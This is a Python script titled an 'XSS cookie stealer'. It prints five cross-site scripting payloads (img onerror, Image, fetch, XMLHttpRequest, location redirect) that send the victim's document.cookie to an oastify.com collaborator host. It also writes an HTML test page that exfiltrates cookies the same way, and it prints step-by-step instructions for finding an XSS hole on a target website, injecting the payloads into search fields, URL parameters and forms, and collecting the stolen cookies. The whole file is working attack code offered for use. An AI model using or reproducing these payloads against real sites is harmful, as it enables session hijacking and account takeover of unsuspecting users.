#!/usr/bin/env python3
"""
Simple XSS Cookie Stealer for Same Website Context
Automatic cookie theft using your collaborator link
"""

def generate_xss_payload():
    """
    Generate XSS payload that automatically steals cookies from current context
    """
    collaborator_url = "zorhp5ksg14qsdctug441fdp5gb7zynn.oastify.com"
    
    print("XSS Cookie Stealer - Same Website Context")
    print("=" * 50)
    print("Collaborator: zorhp5ksg14qsdctug441fdp5gb7zynn.oastify.com")
    print("\nInject these payloads where XSS exists:\n")
    
    # Simple XSS payloads that work in same context
    payloads = [
        # Basic Image payload
        f"""<img src=x onerror="this.src='http://{collaborator_url}/?c='+document.cookie">""",
        
        # Script tag payload
        f"""<script>var i=new Image();i.src='http://{collaborator_url}/?c='+document.cookie;</script>""",
        
        # Simple fetch payload
        f"""<script>fetch('http://{collaborator_url}/?c='+document.cookie)</script>""",
        
        # XHR payload
        f"""<script>var x=new XMLHttpRequest();x.open('GET','http://{collaborator_url}/?c='+document.cookie,true);x.send();</script>""",
        
        # Shortest payload
        f"""<script>location='http://{collaborator_url}/?c='+document.cookie</script>"""
    ]
    
    for i, payload in enumerate(payloads, 1):
        print(f"Payload {i}:")
        print(payload)
        print()
    
    return payloads

def create_simple_test_file():
    """
    Create a simple HTML test file with the XSS payload
    """
    collaborator_url = "zorhp5ksg14qsdctug441fdp5gb7zynn.oastify.com"
    
    html_content = f"""<!DOCTYPE html>
<html>
<head>
    <title>Test Page</title>
</head>
<body>
    <h1>XSS Test Page</h1>
    
    <!-- Injected XSS Payload -->
    <script>
        // Simple cookie theft
        var cookies = document.cookie;
        if (cookies) {{
            // Multiple methods to ensure one works
            try {{
                // Method 1: Image
                new Image().src = 'http://{collaborator_url}/?method=img&c=' + encodeURIComponent(cookies);
            }} catch(e) {{}}
            
            try {{
                // Method 2: Fetch
                fetch('http://{collaborator_url}/?method=fetch&c=' + encodeURIComponent(cookies));
            }} catch(e) {{}}
            
            console.log('Cookies sent to collaborator');
        }}
    </script>
    
    <p>Page content...</p>
</body>
</html>"""
    
    with open("xss_test.html", "w") as f:
        f.write(html_content)
    print("[+] Test file created: xss_test.html")

if __name__ == "__main__":
    print("Automatic XSS Cookie Stealer")
    print("Collaborator: zorhp5ksg14qsdctug441fdp5gb7zynn.oastify.com")
    print()
    
    # Generate payloads
    payloads = generate_xss_payload()
    
    # Create test file
    create_simple_test_file()
    
    print("\n" + "=" * 50)
    print("USAGE INSTRUCTIONS:")
    print("1. Find an XSS vulnerability on the target website")
    print("2. Inject any of the above payloads")
    print("3. When executed, it will automatically:")
    print("   - Extract cookies from current browser context")
    print("   - Send them to: zorhp5ksg14qsdctug441fdp5gb7zynn.oastify.com")
    print("4. Check your collaborator for incoming requests with cookies")
    print("\nExample injection points:")
    print("- Search fields: test\"<script>payload</script>")
    print("- URL parameters: ?q=<script>payload</script>")
    print("- Comment sections")
    print("- Form inputs")
